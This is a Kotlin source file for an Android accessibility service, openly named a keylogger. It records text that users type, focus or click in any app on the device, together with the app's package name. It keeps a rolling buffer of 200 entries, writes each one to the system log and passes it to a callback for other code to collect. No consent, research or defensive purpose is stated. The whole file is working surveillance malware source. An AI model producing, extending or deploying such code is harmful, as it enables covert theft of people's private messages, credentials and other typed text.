package com.build.mythos

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.util.Log

class KeyloggerAccessibilityService : AccessibilityService() {

    companion object {
        private val logBuffer = mutableListOf<String>()
        var onLogUpdated: ((String) -> Unit)? = null

        fun getLogs(): List<String> = logBuffer.toList()
        fun clearLogs() {
            logBuffer.clear()
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        val eventType = event.eventType
        val packageName = event.packageName?.toString() ?: "unknown"
        val textList = event.text

        if (eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
            eventType == AccessibilityEvent.TYPE_VIEW_FOCUSED ||
            eventType == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            
            if (!textList.isNullOrEmpty()) {
                val text = textList.joinToString(" ")
                if (text.isNotBlank()) {
                    val logEntry = "[$packageName] $text"
                    logBuffer.add(logEntry)
                    if (logBuffer.size > 200) {
                        logBuffer.removeAt(0)
                    }
                    onLogUpdated?.invoke(logEntry)
                    Log.d("KeyloggerService", logEntry)
                }
            }
        }
    }

    override fun onInterrupt() {
        Log.d("KeyloggerService", "Service Interrupted")
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        Log.d("KeyloggerService", "Service Connected")
    }
}
